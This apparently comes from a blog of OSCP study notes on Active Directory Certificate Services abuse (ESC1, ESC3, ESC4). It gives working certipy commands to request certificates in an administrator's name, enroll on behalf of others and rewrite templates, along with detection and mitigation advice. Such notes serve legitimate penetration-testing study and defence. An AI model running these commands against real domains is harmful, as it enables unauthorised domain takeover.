---
lang: en
title: "AD CS: finding weak certificate templates, and fixing them"
date: 2026-12-27 11:30:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, adcs, certificates]
description: "The four settings that make ESC1, the neighboring cases, and why a certificate outlives a password change."
---

## When to use this

As soon as a domain has a certification authority, with any account. Templates are often copied once, adjusted until it works, then forgotten.

## Quick commands

```bash
certipy find -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -vulnerable -stdout
certipy find -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -enabled -text
```

The first command shows what your account can use. The second lists all enabled templates, useful to read a setting that the tool does not flag.

## How it works

A certificate can be used to log in to the domain, like a password. A template says who can request one, for what use, and who chooses the name written in it.

### ESC1: four settings at the same time

| Setting | Why it matters |
|---|---|
| your group can enroll | you can make the request |
| the use allows authentication | the certificate opens a session |
| the **requester supplies the subject** | you choose the name |
| no approval, no signature required | nobody checks |

If one is missing, it is not ESC1. With all four, request a certificate in the name of an administrator, then use it:

```bash
certipy account -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -user administrator read
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 \
  -target ca01.corp.local -ca CORP-CA -template WebUser \
  -upn administrator@corp.local -sid S-1-5-21-<DOMAIN>-500
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
```

The `-sid` value matters: since the May 2022 updates, controllers compare the account's identifier with the one in the certificate, and refuse a certificate without it when this check is enforced.

### The neighboring cases

| Case | Weakness |
|---|---|
| ESC2, ESC3 | the certificate allows requests **on behalf of** someone else |
| ESC4 | you can modify the template itself |
| ESC6 | the authority accepts an alternative name in any request |
| ESC7 | you have administration rights on the authority |
| ESC8 | web enrollment accepts a [relayed authentication](/posts/ntlm-relay-who-can-be-relayed-where/) |

ESC3 in two requests:

```bash
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -target ca01.corp.local -ca CORP-CA -template Agent
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -target ca01.corp.local -ca CORP-CA -template User \
  -pfx user.pfx -on-behalf-of 'CORP\administrator'
```

ESC4: save the template, change it, use it as in ESC1, then restore it at once. In between, **the whole domain** is exposed, so do this in a lab, or in an assignment with written approval:

```bash
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -save-configuration webuser.json
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -write-default-configuration
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -write-configuration webuser.json -no-save
```

## Common mistakes

- **Trusting a template that is not published.** It must be enabled on an authority to be used.
- **`KDC_ERR_PADATA_TYPE_NOSUPP`.** The controller does not accept certificates for Kerberos. Certipy can try LDAPS instead: `-ldap-shell`.
- **`KDC_ERR_CERTIFICATE_MISMATCH`.** The identifier is missing or wrong: check `-sid`.
- **Changing the victim's password and thinking it is over.** The certificate stays valid until it expires or is revoked.
- **Keeping `.pfx` files.** They are worth a password. Encrypt them, then delete them at the end.

## Detection and mitigation

- Remove "supply in the request" from templates that allow authentication. Failing that, require the approval of a manager.
- Restrict enrollment to the groups that need it, and check who can modify the templates and the authority.
- Protect the authority like a domain controller: its key can sign any identity.
- Enable auditing on the authority, and follow events 4886 and 4887 (request, issue), as well as 4768 with a certificate for a privileged account.
- During an incident, revoke the certificates as well as changing the passwords.

## References

- [Certipy: privilege escalation](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Certified Pre-Owned (SpecterOps)](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- [KB5014754: certificate-based authentication (Microsoft)](https://support.microsoft.com/topic/ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [MITRE ATT&CK T1649: Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)
